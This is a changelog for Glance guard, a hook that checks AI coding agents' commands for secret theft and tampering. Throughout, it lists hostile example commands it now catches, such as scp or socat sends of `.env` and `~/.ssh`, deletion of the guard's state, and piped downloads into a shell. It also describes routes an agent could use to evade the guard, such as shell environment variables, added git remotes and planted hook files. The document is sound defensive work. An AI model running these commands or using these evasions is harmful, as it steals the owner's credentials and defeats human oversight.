# Changelog

Notable changes to the Rust version of Glance guard. Newest first.

Each entry is a paragraph that opens with a bold headline: one sentence that
stands alone. Its detail follows on the next lines. Entries sit under `###`
groups. A release's notes list only the headlines and link here for the detail.

## Unreleased

A project's settings can set environment variables for the guard's hook, so the
guard no longer takes its switches from the environment. Entries under
**Breaking** need a change on your side.

### Breaking

**`guard install` now writes Cursor's hooks, so run `glance-guard guard install`
again.** Until then, `guard status` says Cursor will not run the hook and
fails. The hooks go in `~/.cursor/hooks.json`, and your comments there stay. Cursor
runs the guard once on a call, though it also runs Claude Code's hooks.

**`GLANCE_DISABLE` is gone, and `pause`, `resume`, `disable` and
`enable` switch the guard off and on.** `pause` takes `20m`, `1h`, `4h` or `8h`
and ends by itself. `disable` lasts until `enable`. All four refuse inside an
agent session. `guard status` says so when `GLANCE_DISABLE` is still set.

**`GLANCE_HOME` is gone, and `--state-dir <path>` moves the guard's
state.** Every command takes it. Give it to `guard install` and the hook and
every command use that folder. Without it the state is in `~/.glance`.

**`GLANCE_HOOK_TIMEOUT_MS` is gone, and `hook_timeout_ms` in
`~/.glance/config.json` sets the hook's time limit.** The default is 8 s. The
guard keeps it between what the checks that are on need and 14 s, and keeps
`judge.timeout_ms` at 10 s or less.

**`AI_PROVIDER` is no longer read.** To switch the judge off, set
`{"judge": {"enabled": false}}` in `~/.glance/config.json`.

**An empty `AI_API_KEY` or `ANTHROPIC_API_KEY`, with no key in the
other, makes the judge ask.** Before, the judge was skipped. Set a key, or turn
the judge off.

**`allow-write`, `allow-host`, `approve-tool`, `pause` and `disable`
run only from your own terminal.** They exit 2 when their input is not a
terminal, as it is under a script, a pipe or an agent.

**D2 no longer treats the names `glance` and `glance-scanner` as the
guard.** Only `glance-guard` is.

**The rule "D2 self-protection" is now "D2 tamper protection".** This
matters only if you match the rule's name in a denial or in the log.

**The hosts in `package.json` are no longer known hosts.** An agent could write
a `homepage` there and then send a secret to it. A `curl` or an upload to your
own registry or homepage is now checked like any other. `npm publish` and other
package managers are as before. To allow such a host again, run
`glance-guard allow-host <host>`.

**`guard install` writes a hook that Claude Code starts without a shell. Run
`glance-guard guard install` again.** With the old hook, a project's settings
could set a variable that ends the shell before the guard runs, and every call
then went unchecked: `BASH_ENV` with Git Bash on Windows, and `SHELLOPTS` where
`sh` is bash. `guard status` warns about a hook that a shell starts: one with
no `args`, or one whose command is a shell. The new one needs Claude Code
2.1.139 or later, and blocks every call under an older one, unless the guard's
path has a space or another character a shell reads.

### Added

**`"trace": true` in `~/.glance/config.json` turns the trace on.**
`GLANCE_TRACE=1` still turns it on for one run.

**`guard status` shows the guard's state, its state folder, its time limit and
the variables a project sets for it.** It names up to 16 guard-related variables
for each project settings file, says what each does, and counts the rest. It
never prints a value.

**`guard status --json` prints whether the guard runs as JSON.** It has the
guard's state, when a pause ends, and for each harness whether it runs the hook
and why not. The exit status is the same as without the flag.

**`guard install --managed` registers the hook for every user of the machine, in
Claude Code's managed settings and Cursor's machine-wide hooks file.** No project
can switch Claude Code's managed hook off. It needs `sudo`, or an administrator's
terminal on Windows. `guard uninstall --managed` removes it.

**The hook reads Cursor's payloads.** Shell commands come from
`beforeShellExecution`, where an ask stays an ask. MCP calls come from
`beforeMCPExecution` and every other tool from `preToolUse`, where Cursor cannot
show an ask, so an ask there is a deny. The deny says so, and what the owner can
do.

**`guard install` and `uninstall` take each harness found, or the ones named.**
Found means `~/.claude` or `CLAUDE_CONFIG_DIR`, and `~/.cursor`. With neither,
install fails: start Claude Code or Cursor once first. `--harness cursor` takes
Cursor alone, and fails, writing nothing, if Cursor is not set up. Named,
`uninstall` also says which harnesses keep the hook.

**`guard config` shows the settings in force that decide which calls are
stopped.** It lists the checks that are on, D2's action for each class of agent
file, D5's mode, D7's allowlist and the judge, as text or with `--json`. A
mistyped value in `~/.glance/config.json` shows as the default the guard uses
instead. Limits, `trace` and the judge's endpoint and proxy are not listed.

**Commands that change the guard refuse to run in a Cursor agent's shell.**
Cursor marks those shells with `CURSOR_AGENT=1`, as Claude Code marks its own
with `CLAUDECODE=1`.

**Under Cursor, the judge, D5 and D7 see the owner's messages and the agent's
earlier calls.** The hook reads them from Cursor's session transcript. Text
that Cursor adds to a message, such as an attached file, is not counted as the
owner's.

**`guard show --json` prints a project's exemptions as JSON.** It lists the
hosts you allowed apart from the built-in ones and those of the git remotes.

**D2 protects Cursor's hooks for every user of the machine.** Their folder is
`/Library/Application Support/Cursor` on macOS, `/etc/cursor` on Linux and
`C:\ProgramData\Cursor` on Windows.

### Changed

**The guard knows 97 common developer hosts by default, up from 14.** They are
model providers, git hosts, package registries, language installers, container
registries, system packages and cloud APIs, each with the hosts under it. A send
to one is not questioned, even with a secret in it, and a script piped from one
into a shell asks where it was denied. Object storage, app hosting and webhooks
stay unknown. `glance-guard guard show` lists them all.

**`guard status` reports each harness on the machine, and fails if one of them
will not run the hook.** The guard's own lines come first, then a block per
harness. `settings`, `hook runs` and `guard running` are now `claude-code file`,
`runs` and `running`, with the same for `cursor`, and `hook command` is now
`claude-code command`. `hook installed` is gone.

**The help of `guard install` and `guard status` speaks of harnesses, not only
Claude Code.** So do the note on a lowered time limit and the deny for removing
the guard's hook file.

**The license is now the Apache License 2.0.** It includes a patent grant from
each contributor, and a copy you share keeps `LICENSE` and the new `NOTICE` file,
which the crate and each release now ship.

**D5 calls a package new only when it was first published inside the
`d5_fresh_days` window, 90 days by default.** It no longer compares the date
with when the project started, so the guard no longer runs `git log` or reads a
manifest's modified time. An older package that was published after the project
started now asks as an established package, where it could be denied before.

**D2 denies a command that names `glance-guard` together with `allow-write`,
`allow-host`, `approve-tool`, `pause` or `disable`, even if it only mentions
them.** So `git commit -m "glance-guard allow-write docs"` is denied.

**D2 denies a run of `glance-guard` unless every argument is a plain word.** An
argument the shell fills in when it runs, the input of `xargs` and a line that
does not parse are all denied.

**The guard reads a project's git remotes from the repository's config file and
no longer starts `git` for them.** A variable that a project's Claude Code
settings set for the hook, such as `GIT_CONFIG_COUNT` or `GIT_DIR`, could add a
host to the egress allowlist, and now cannot. A remote behind an `insteadOf`
alias, in an included config file or in the user's own git config is no longer
a known host, so a send to it asks until the owner runs `allow-host`. The same
goes for a repository whose `.git`, `HEAD` or config is a link, or is owned by
another user such as root.

**D2 asks before an agent changes a repository's git remotes.** A remote's host
is a known host, so an agent could add one and then send a secret there. `git
remote add`, `set-url` and `rename`, `git config` on a remote's address or an
`insteadOf` rewrite, and a write to `.git/config`, a submodule's config or a
checkout's `.git` file now ask. `git.exe` counts as
`git`, also for the ask about `core.hooksPath`.

**A hook command with an argument the hook does not take, or `--state-dir`
without a path, blocks every call.** The block and `guard status` name the
command that fixes it.

**Each wait for the network stops 0.5 s before the hook's time limit
and asks.** Only the last 64 MB of a transcript is read.

**On Windows, a write or a delete through a Git Bash link under `/proc` or
`/dev` asks, and more spellings of a drive are read as the drive.** D2 cannot
follow such a link, so it asks, also after a `cd` into one. `/dev/null` and a
read are as before. A drive is also matched as `c/…` after `cd /`, where a
relative path climbs above its own drive, and as the admin share `c$` of any
host. `E:name` is read both under the working directory and under `E:`'s root.

### Fixed

**D4 no longer asks about a large file that stays on the machine.** For example
`psql db < big.sql && curl https://prod.example/health`. Before, D4 compared the
largest file in the command with every host in it. Now it compares each send with its
own host, and names the host that the file goes to.

**D3 stops a send that `sshpass` or `socat` makes.** For example
`sshpass -p x scp .env host:`, or `cat .env | socat - TCP:host:443`. A `socat`
between local ends, such as sockets and ptys, sends nothing. The other checks
see the program behind `sshpass` too, and D5 asks about `socat - TCP:host:80 | sh`.

**D3 stops a send of a credentials file from inside its folder.** For example
`cd ~/.ssh && scp id_ed25519 host:`. Before, D3 knew such a file only when the
command named the folder beside it. D3 counts only a file that exists.
A `cd` in `( … )` or `bash -c` ends there.

**D2 stops one-line code that writes the agent's own files with a common write
call.** For example `php -r "file_put_contents('.mcp.json','x');"` and
`deno eval "Deno.writeTextFileSync('.mcp.json','x')"`. The calls added are
`file_put_contents`, Deno's `writeTextFile`, Node's `appendFile`, Python's
`write_bytes` and `Bun.write`.

**D2 follows a move made by `env -C`, by a `cd` inside a function, or by a `cd`
to a path that starts with `$PWD`.** For example `env -C .. rm -rf .glance`,
`f() { cd ..; rm -rf .glance; }; f` and `cd "$PWD/.." && rm -rf .glance`.
Before, D2 did not see that each of these deletes the guard's state directory.
`sudo -D` is followed too, and `$PWD` after a `cd` is the new folder, also inside
`bash -c`.

**No part of a secret that crosses a length limit reaches the judge.** The judge
takes the secrets out of an owner message or an earlier call before it cuts
either to length, so a secret across the cut is found and hidden.

**The guard reads the host of `ssh`, `sftp`, `scp`, and `rsync` without a user in
front.** For example `scp .env prod:/srv`. Before, D3 denied such a send even after
`allow-host prod`. D4 and the judge now see these hosts too. `allow-host` also takes
a name with a `_`.

**D3 stops a send when one of its `ssh`, `sftp`, `scp`, or `rsync` hosts cannot be
read.** For example `scp git@github.com:/.env "me@$NEW:/"`. Before, the allowed host
beside it let the send through.

**D3 stops a send of a folder that contains credentials.** For example
`scp -r ~/ host:`, or `rsync -a ./ host:/srv` in a project with a `.env`. D3 lists
the names in a folder that `scp -r`, `rsync`, or `tar` sends, up to 10,000. To send
the rest of the folder, exclude the file.

**D3 lets a template such as `.env.example` through.** It holds no secret.

**A tool allowed with `approve-tool --session` no longer skips every check.** It
skips only the checks on the tool itself, such as a changed definition (D1).
Before, it could send a secret to any host. The log no longer has the source
`allowlist`.

**D3 stops a send of `~/.ssh`, `~/.aws` or `~/.gnupg`, or of a file in one.** For
example `scp -r ~/.ssh host:`. Before, it knew only a few files there by name.
You can still send public keys, and `config`, `known_hosts`, and
`authorized_keys` from `.ssh`.

**D3 no longer stops a command that names a credentials file but does not send
it.** For example `ssh -i ~/.ssh/id_rsa host`, `rsync --exclude .env` and a pull
request body with `` `.env` `` in backticks.

**Under `dontAsk`, an ask that becomes a deny is worded as a deny.** Before, the
agent got the ask's own text, such as "It is not blocked because…", which reads
as an allow. Now it opens as a block and gives what the call does, why that is a
risk, that the session never asks, and what the owner can do. It leaves out the
ask's own lines, such as why the call is raised rather than blocked. An ask now
says what a call does in the present tense, as in "This call uploads data to
paste.rs.", so the same words read right in both.

**Every deny tells the agent to report what the owner can do, with the block.**
It ended "Report the block and stop.", and in Cursor an agent reported the
block but left out the grant command. Cursor shows the owner only the agent's
reply.

**A write to a project's `.codex/config.toml` or `.codex/rules/` is denied, and
so is one to `~/.codex/rules/` or `~/.codex/hooks.json`.** The config sets
Codex's approval policy, sandbox and MCP servers, and a rule can run a command
outside its sandbox without asking. In another project the config and rules ask.
Before, all four were allowed, except `~/.codex/hooks.json`, which asked.

**On Windows, a Git Bash path such as `/c/Users/me/.glance` is read as the drive
it names.** So are `/cygdrive/c/…` and this machine's admin share,
`//localhost/c$/…` or `//127.0.0.1/c$/…`. Before, D2 did not match such a path
against a folder it protects by full path: the guard's state, its program and
Claude Code's folder.

**A command that writes many different files is checked in a fraction of the
time.** On macOS, 256 KB of distinct targets took 3.1 s and takes 0.6 s, and
240 long names took 6.5 s and take 0.02 s. On a slow file system, such as a
Windows drive under WSL, such a command could take the hook past its time limit,
so the call ran unchecked.

**A very long install command is checked in about 40% less time.** On a slow
machine, one close to the 4 MB limit on what is scanned could take the hook past
its time limit, and the call then ran unchecked.

**A D2 ask names the file by its real path.** For
`cd ~/.claude/projects/p/memory && echo x > note.md`, the reason said only
`note.md`, and a long path was cut to `~/.claude/…/memory/note.md`. Every D2 ask
that names a file it writes or deletes now gives the whole real path, such as
`/Users/me/.claude/projects/p/memory/note.md`, or each path when the call may
reach more than one. The path stays as written only where the guard cannot tell
the directory, such as after `cd "$X"`.

**A `hooks.json` directly in a dot folder is guarded as a hook script.** Such a
file, for example `.codex/hooks.json`, names what an agent runs as hooks. A
write to it or a delete of it is denied in the working directory and asked
about outside it. Before, an agent could register a hook of its own there: the
write got no D2 verdict, or only an ask under `.windsurf/`.

**A hook script deleted after a `cd` asks.** The guard looked for it only in the
call's own directory, so `cd src/hooks && rm a.ts` was not raised.

**A temporary AWS access key id and a Stripe live key are secrets by their form.**
Some temporary ids (`ASIA…`) have too little entropy for the default
`secret_min_entropy_bits_per_char`, so D3 let a call send one. A random Stripe
live key (`sk_live_…` or `rk_live_…`) was a secret already at the default. Its
form matters only for one with little entropy, or after you raise that setting.

**The guard looks for every value a secret has.** It kept one value per name,
so a placeholder in an env file read later hid the real value of the same name
from D3. With `API_KEY` set in the environment and `API_KEY=sk-xxxxxxxxxxxxxxxx`
in `.env`, a call could send the real key.

**The trace marks a call the judge skipped.** With no key, or with the judge
off, a consequential call is allowed without a model reading it, and its trace
line read like one the judge allowed. The line now has `judge_skipped` with the
reason, and its card in `glance-guard log --trace` reads `rule: judge (skipped)`.

## 0.3.0

The hook, every detector, the judge and the command line work. Each recorded
decision of the TypeScript version, 0.2.0, comes out the same, except for the
differences below.

### The guard's own files

**The guard protects the program that runs and every folder above it, rather
than an npm package.** An agent cannot install or remove the guard with `cargo`.

**Unpacking an archive or copying a folder into the folder that holds the
program asks.**

**A program named `glance-guard` in any `bin` folder counts as the guard's
own.** It already did for a path the guard cannot resolve.

**The guard finds one of its own commands behind a keyword, as in
`if …; then`.**

### Agent files

**`.cursorrules` and anything under `.windsurf/` are standing instructions where
no other rule claims the path.** So a write asks and a delete is denied.

**`~/.claude.json`, `~/.codex/config.toml` and a `.cursorrules` in home or one of
its dot folders are home agent config.**

**`.vscode/settings.json` is agent settings, so a write to it is denied in the
cwd and asks outside it.** It can auto-approve the tools and terminal commands
of VS Code's agent. 0.2.0 allows both.

**A `NotebookEdit` that names no other path is judged by its `notebook_path`, as
a `Write` to that path is.** 0.2.0 found no path in it and asked about every
one, so an ordinary notebook is now allowed, and one that is an agent file
follows that file's class. The judge's history of the session names the
notebook too.

**On macOS, D2 reads protected names in any case, as Windows does.** So
`.CLAUDE/settings.json` and `.Mcp.json` are the files they reach there. A path
with `//`, as in `$X/.git//hooks/pre-commit`, is read as one with `/`. 0.2.0
misses both.

### Secrets and sends

**A `.env` file with Windows line endings is read, so its secrets are known.**

**A `.env` that is a named pipe no longer makes the guard hang.** It is not
read.

**D3 checks a send inside a nested command line, such as `bash -c 'curl …'` or
`x=$(curl …)`.** It checks it with what its pipeline feeds it, as in
`cat .env | bash -c 'curl -d @- …'`, and behind a keyword, as in `if curl …`.
0.2.0 does not see it.

**D3 reads an argument with a space as a path when it names a file that holds
credentials.** For example `wget --post-file='my dir/.env'` or
`scp 'my dir/.env' h:`. Any other argument with a space is still prose. 0.2.0
skips such a path.

**D3 no longer asks about a credentials file that only a `#` comment names.**
For example `git bundle create b HEAD # keys live in ~/.aws/credentials`. 0.2.0
asks.

**D3 finds a file that a send opens after a `;`, `&&`, `|` or line break in
quotes.** For example `curl -H 'a;b' -d @.env …`. 0.2.0 misses it.

**D6a reads more forms of `curl -T` and of the metadata service's address.** It
reads `curl -T` after other switches that take no value, as in `-sT`, and with
its value glued on, as in `-Tx`, an upload to storage or a bare address without
a scheme, and the metadata service written as `[::ffff:169.254.169.254]` or
`169.254.169.254.`. 0.2.0 misses these.

### Reading the shell

**A redirect anywhere in a command hides none of its words.** So the guard stops
`glance-guard >/dev/null guard uninstall` and `>/dev/null bash -c '…'`. 0.2.0
drops those words.

**The lines after a here-string, or after a `<<x` that opens no heredoc, are
checked as commands.** That is after `<<<x`, and after a `<<x` in quotes, in a
comment or in `$((1<<x))`. 0.2.0 takes them for the text of a heredoc.

**A heredoc that a shell runs, as in `bash <<EOF` or `cat <<EOF | sh`, is checked
as commands.** 0.2.0 takes it for data.

**D2 and D3 read more ways that a shell runs a string.** They read `$SHELL -c`,
`bash -c -- '…'`, `env -iS`, `trap '…' EXIT`, `find -exec sh -c`, `source <(…)`,
`builtin`, `busybox sh`, `ash`, `sudo -iu me` and `X+=1 bash -c`. They also read
a heredoc fed to `sudo -s`, text that a here-string or heredoc feeds to a shell
with operands, and `\"` in backticks inside double quotes. D5 follows a download
in `$SHELL -c`, `bash -c -- '…'`, `env -iS`, `trap`, `find -exec`,
`builtin source`, `busybox sh`, `ash` and `sudo -iu me`. 0.2.0 misses all of
these.

**The cap on writes to one file counts those in `case` arms, function bodies and
`<(…)` too.**

**A command with more than 1,000 parentheses inside words asks.**

**The guard asks before a command that its shell parser cannot read reliably.**
A few rare forms that the TypeScript version could read now ask too, such as a
double `! !` or a `}` inside `${ …; }`.

### Installs and downloads

**D5 checks what `uvx`, `bunx`, `pipx run`, `uv tool run`, `pip3.12` and
`python3 -m pip` install.** It also checks the package that `npx -p` names, a
Python package with an `@` version, as in `ruff@latest`, and the command of an
installer that another one runs, as in `npx npm@10 i x`. D7 and
`glance-guard scan` read the same installs. By default D5 only records them.

**D5 checks an install behind `watch`, as in `watch -n 5 npm i x`.** It already
did behind `time`, `nice`, `timeout` and `xargs`.

**D5 checks the package that a command such as `npm exec` runs, and the ones its
flags name.** Such commands include `npm exec`, `pnpm dlx`, `yarn dlx`, `bun x`
and `npm create`. 0.2.0 also took the words after it for packages, so for
`npm exec prettier src` it looked up `src` too. Except after `npx`, `bunx`,
`uvx` and `pipx run`, D5 still does that if two or more words follow, or if they
can start another command. Where D5 cannot tell which word is the package, as
after a flag without a `=` that it does not know, it checks every word, also for
`npx`.

**D5 checks at most 100 packages of one command, and asks if there are more.**
It cuts a name after 214 characters, the most npm allows, and never takes it for
one that the project already has.

**D5 reads an install behind a flag with a value, under npm's other verb names,
and with a manager's name in any case or with `.exe` or `.cmd`.** For example
`npm --prefix d i x`, `pnpm -C d add x`, `npm ins`, `npm x`, `npm init x`,
`pnpx`, `NPM i x` or `npm.exe i x`. 0.2.0 skips these.

**D5 reads an install from a URL or a repository, and asks about it like one
from a requirements file over the network.** For example
`pip install git+https://…`, `npm i owner/repo` or `cargo install --git …`. D7
counts it as a source. 0.2.0 skips it.

**D5 stops more ways to run a download.** It denies them for a host the project
has not used before and asks for one it has, as 0.2.0 does only for
`curl … | sh`:
- `bash <(curl …)`, `curl … | python3`, and saving a file and then running it
  in the same command. 0.2.0 allows these.
- `sh -c "$(curl …)"` and `eval "$(curl …)"`. 0.2.0 asks for any host.

**For `curl $URL | sh`, the question and the trace say that the command does not
name the host.** 0.2.0 says that the project already trusts it.

**D5 asks about a command that hands a shell more code than the guard can read,
or that nests too deep for it.** So such a command asks with D2 off too.

**D5 and D7 check an install inside a nested command line, such as
`bash -c 'npm i x'`.** By default D5 only records it. 0.2.0 does not see it.

**With `d5_mode` set to `enforce`, D5 denies a package that does not exist even
when the same command pipes a download from a known host into a shell.** 0.2.0
asks.

### Logs and the judge

**`glance-guard log` and `glance-guard scan` no longer print control characters
as they are.** They show a control character that is white space as a space, and
any other control character, format character or line or paragraph separator as
`�`, so a value cannot drive the owner's terminal or reorder or hide text. 0.2.0
prints them.

**The logs, and the quote in a question about an agent file, show
`<secret:NAME>` in place of a secret.**

**Only what the owner wrote counts as the owner's words.** Text that Claude Code
adds to the session, such as a skill's instructions or a summary, does not. A
message that the owner sends while the agent works now does.

**"Turns since you spoke" counts the agent's replies, not the lines of the
transcript.** So the judge is asked less often after a fetch.
